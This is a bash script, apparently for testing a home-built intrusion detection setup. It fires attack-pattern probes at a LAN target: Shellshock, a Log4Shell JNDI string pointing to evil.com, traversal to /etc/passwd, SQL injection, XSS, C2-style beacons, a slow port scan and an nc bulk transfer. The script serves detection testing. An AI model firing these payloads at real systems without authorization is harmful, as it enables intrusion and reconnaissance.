#!/usr/bin/env bash
# Fires a handful of distinct attack-pattern probes at a target on the LAN: steps 1-6 are
# signature-shaped payloads for Layer 1 (Suricata); steps 7-8 are flow-statistic anomalies with
# no matching signature, for Layer 2 (the benign-only-trained Isolation Forest) -- both exist to
# show L1 and L2 catching different things on the same two devices.
# Run this on the ATTACKER machine, pointed at the NIDPS laptop's IP.
#
# Usage: ./attack_sim.sh <target-ip> [target-port] [odd-port]
set -uo pipefail

TARGET="${1:?Usage: $0 <target-ip> [target-port] [odd-port]}"
PORT="${2:-8000}"
ODD_PORT="${3:-31337}"
BASE="http://$TARGET:$PORT"

echo "== Make sure a target web server is listening (on the laptop, in another terminal): =="
echo "   python3 -m http.server $PORT"
echo ""
read -p "Press enter once that's running..." _

echo "[1/8] Shellshock-style payload..."
curl -s -m 3 "$BASE/cgi-bin/test.cgi" -H "User-Agent: () { :; }; echo vulnerable" -o /dev/null
sleep 1

echo "[2/8] Log4Shell-style JNDI probe..."
curl -s -m 3 "$BASE/\${jndi:ldap://evil.com/a}" -o /dev/null
sleep 1

echo "[3/8] Directory traversal..."
curl -s -m 3 "$BASE/../../../../etc/passwd" -o /dev/null
sleep 1

echo "[4/8] SQL injection pattern..."
curl -s -m 3 "$BASE/?id=1' OR '1'='1" -o /dev/null
sleep 1

echo "[5/8] XSS pattern..."
curl -s -m 3 "$BASE/?q=<script>alert(1)</script>" -o /dev/null
sleep 1

echo "[6/8] Simulated C2 beacon (5 periodic check-ins to a known-bad-style URI)..."
for i in 1 2 3 4 5; do
  curl -s -m 3 "$BASE/gate.php?id=$RANDOM" -o /dev/null
  sleep 3
done
sleep 1

echo "[7/8] Slow/low-and-slow port scan (one port every 4s, no signature-triggering burst)..."
for p in 21 22 23 25 53 110 139 143 443 445 993 995 1433 3306 3389 5900 8080 8443; do
  (exec 3<>"/dev/tcp/$TARGET/$p") 2>/dev/null && echo "      $p open" || true
  exec 3>&- 2>/dev/null || true
  sleep 4
done
sleep 1

echo "[8/8] Unusual-port bulk transfer (anomalous volume/port for this baseline)..."
echo "      On the laptop, in another terminal, first run:  nc -lvp $ODD_PORT > /dev/null"
read -p "      Press enter once that's listening..." _
head -c 20000000 /dev/urandom | nc -q2 "$TARGET" "$ODD_PORT"

echo ""
echo "Done. Check the dashboard / 'SELECT * FROM verdict ORDER BY verdict_id DESC LIMIT 10' on the laptop."
